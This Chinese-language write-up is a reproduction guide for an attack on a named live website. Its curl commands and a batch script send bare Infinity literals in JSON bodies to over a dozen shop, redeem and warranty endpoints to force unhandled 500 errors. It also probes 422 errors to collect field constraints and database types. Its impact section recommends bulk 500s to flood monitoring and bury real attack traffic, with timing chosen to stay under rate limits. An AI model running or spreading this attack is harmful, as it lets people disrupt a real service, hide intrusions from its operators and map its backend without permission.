# gptteam.top 全站 JSON POST 端点 Infinity/NaN → 未处理 500

## 1. 前置与适用面

- 目标：`https://gptteam.top`（FastAPI 后端，Pydantic v2 校验，Cloudflare 前置，源站 nginx）。
- 凭据：无。不需要账号、Cookie、`lookup_pass`、验证码。
- 出口：工作机直连即可，Cloudflare 与源站 nginx 都放行裸 `Infinity` / `-Infinity` / `NaN`（这是 Python `json.loads` 默认接受、标准 JSON 不接受的字面量）。
- 请求必须 `Content-Type: application/json`，用 `--data-binary` 传原始字节，避免 shell/客户端改写。

## 2. 单点复现（阳性）

```bash
BASE=https://gptteam.top
curl -i --noproxy '*' -A "$ARTEX_UA" \
  -H 'Content-Type: application/json' \
  --data-binary '{"team_id":Infinity,"seat_kind":"long","months":1}' \
  "$BASE/shop/quote"
```

期望回显：

```
HTTP/2 500
content-type: text/plain; charset=utf-8
cf-cache-status: DYNAMIC
server: cloudflare
content-length: 21

Internal Server Error
```

同 endpoint、同一秒的阴性对照（只把 `Infinity` 换回合法整数）：

```bash
curl -i --noproxy '*' -A "$ARTEX_UA" \
  -H 'Content-Type: application/json' \
  --data-binary '{"team_id":9,"seat_kind":"long","months":1}' \
  "$BASE/shop/quote"
# HTTP/2 200  content-length: 675
# {"success":true,"team_id":9,"promo":null,"quote":{"seat_type":"standard","term_type":"long","months":1,...}}
```

## 3. 跨端点批量复现

同一 payload 换字段、换路径，全部 500 且 body 字节一致（sha256 `e41656eb2ba6c629`，即 21 字节 `Internal Server Error`）：

| 端点 | 注入字段 | 结果 |
|---|---|---|
| POST /shop/locks | team_id / seat_kind | 500 21B |
| POST /shop/orders | email / expected_amount / invoice.title | 500 21B |
| POST /shop/orders/{token}/invoice | title | 500 21B |
| POST /redeem/preview | code | 500 21B |
| POST /redeem/verify | code | 500 21B |
| POST /redeem/confirm | code / team_id | 500 21B |
| POST /redeem/assign | code / email | 500 21B |
| POST /warranty/check | captcha_answer | 500 21B |
| POST /shop/renewals/unlock | email | 500 21B |
| POST /shop/renewals/quote | team_id | 500 21B |
| POST /shop/renewals/orders | months | 500 21B |

批量脚本（先跑对照，再逐端点试两个字段；1.6s 间隔）：

```bash
BASE=https://gptteam.top
UA="$ARTEX_UA"
req() { curl -s -o /tmp/b.$$ -w '%{http_code} %{size_download}' --noproxy '*' -A "$UA" \
        -H 'Content-Type: application/json' --data-binary "$2" "$BASE$1"; echo " $1 $2"; }

# 阴性对照：合法体
req /shop/quote '{"team_id":9,"seat_kind":"long","months":1}'

# 阳性：已声明字段逐个注入
req /shop/quote            '{"team_id":Infinity,"seat_kind":"long","months":1}'
req /shop/locks            '{"team_id":Infinity,"seat_kind":"long","email":"a@b.co"}'
req /shop/locks            '{"team_id":9,"seat_kind":Infinity,"email":"a@b.co"}'
req /shop/orders           '{"team_id":9,"seat_kind":"long","months":1,"email":Infinity}'
req /shop/orders           '{"team_id":9,"seat_kind":"long","months":1,"expected_amount":Infinity}'
req /redeem/preview        '{"code":Infinity}'
req /redeem/verify         '{"code":Infinity}'
req /redeem/confirm        '{"code":Infinity,"team_id":Infinity}'
req /redeem/assign         '{"code":Infinity,"email":Infinity}'
req /warranty/check        '{"email":"a@b.co","captcha_answer":Infinity,"captcha_token":"x"}'
req /shop/renewals/unlock  '{"email":Infinity,"captcha_token":"x","captcha_answer":"1"}'
req /shop/renewals/quote   '{"team_id":Infinity,"seat_kind":"long","months":1}'
req /shop/renewals/orders  '{"months":Infinity,"team_id":9}'
sleep 1.6
```

判据：`500 21` 即命中；`200 675`/`4xx` 为未命中。`/shop/renewals/unlock` 未持任何 pass 也照样 500，说明崩在校验层、早于鉴权。

## 4. 机制判定（三条对照，别省）

1. **未声明字段被忽略 → 崩溃点在错误响应序列化，不在 handler**
```bash
curl -i --noproxy '*' -H 'Content-Type: application/json' \
  --data-binary '{"team_id":9,"seat_kind":"long","months":1,"zzz":Infinity}' \
  https://gptteam.top/shop/quote
# 200 675B —— Pydantic 忽略未声明字段，不产生校验错误，也就没有含 inf 的错误详情
```

2. **深度嵌套走的是 400，不是 500**
```bash
python3 - <<'PY' > /tmp/deep.json
print('['*100000 + ']'*100000)
PY
curl -i --noproxy '*' -H 'Content-Type: application/json' \
  --data-binary @/tmp/deep.json https://gptteam.top/shop/quote
# 400 {"detail":"There was an error parsing the body"}
```
说明 body 解析异常有兜底；只有「校验失败 → 错误响应 JSON 序列化」这一层没有兜底。

3. **500 之后无降级**
```bash
curl -s -o /dev/null -w '%{http_code} %{size_download}\n' --noproxy '*' \
  -H 'Content-Type: application/json' --data-binary '{"team_id":9,"seat_kind":"long","months":1}' \
  https://gptteam.top/shop/quote
# 立即恢复 200 675B；months=2 同样 200 675B —— 不是进程崩溃，是单请求异常
```

根因链：Pydantic v2 对 `Infinity` 判为类型/范围错误 → `ValidationError` 详情里保留 `input=inf` → FastAPI 用 `JSONResponse(json.dumps(..., allow_nan=False))` 序列化错误体 → `ValueError: Out of range float values are not JSON compliant` → 该异常发生在异常处理路径内，无全局兜底 → 最终返回框架默认 21B 纯文本 500。

## 5. 附带的 422 探测面（同一入口顺手拿）

正常 JSON 但越界时返回 422，泄露 DB 类型与字段约束：

```bash
curl -s --noproxy '*' -H 'Content-Type: application/json' \
  --data-binary '{"team_id":9223372036854775808,"seat_kind":"long","months":1}' \
  https://gptteam.top/shop/quote
# {"detail":[{"type":"less_than_equal","loc":["body","team_id"],
#   "msg":"Input should be less than or equal to 9223372036854775807",
#   "input":9223372036854775808,"ctx":{"le":9223372036854775807}}]}
```

- `team_id` 上限 `9223372036854775807` → bigint/Postgres。
- `seat_kind` 模式 `^(long|short)$`（非法值 → `string_pattern_mismatch`）。
- `months` 区间 `ge=1 / le=36`。
- `code` 长度上限 64（超长 → `string_too_long`）。
- `email` 严格格式校验。

把这些字段名与类型一次抓全，后续打 `/shop/orders`、`/redeem/*` 时不用再猜 body。

## 6. 影响与用法

- 零成本批量刷 500：单发 1.6s，脚本可并发；每个 500 都是 21B、`text/plain`、无 `x-request-id`/`x-process-time`/Server 版本，可作为稳定指纹（响应体 sha256 恒 `e41656eb2ba6c629`）。
- 污染监控/告警与访问日志，把真实验证流量埋进大量 500 里；同时 500 恒 21B 这个特征可用来确认「命中的是同一套 FastAPI + Pydantic v2」。
- 500 不计入「已处理」路径，但 origin nginx 仍计数：连发约 20 个 POST 后回 `564B HTML 429`（`<hr><center>nginx</center>`），Cloudflare 透传。做批量时按 1.6s/发并预留退避。

## 7. 失败时的常见原因

- 请求体被客户端改写：Windows/PowerShell 下内联 `-d` 会吃引号导致 Content-Length 不足，先 `--data-binary @file`，并用 `-v` 核对 `Content-Length`。
- 用了未声明字段（如 `zzz`）：字段被忽略，返回 200，不是漏洞失效。
- 把 `Infinity` 写成字符串 `"Infinity"`：走字符串类型校验，回 422，不触发序列化崩溃。
- 目标前置层拦截裸字面量：先在 `/shop/quote` 打阳性对照，确认 500/21B；如果回 400/403，检查是否走了别的边缘节点或 WAF 变体。
- 端点路径大小写/尾斜杠不一致：`/shop/renewals/unlock` 与 `/shop/renewals/unlock/` 在不同前置层表现不同，按原始路径复现。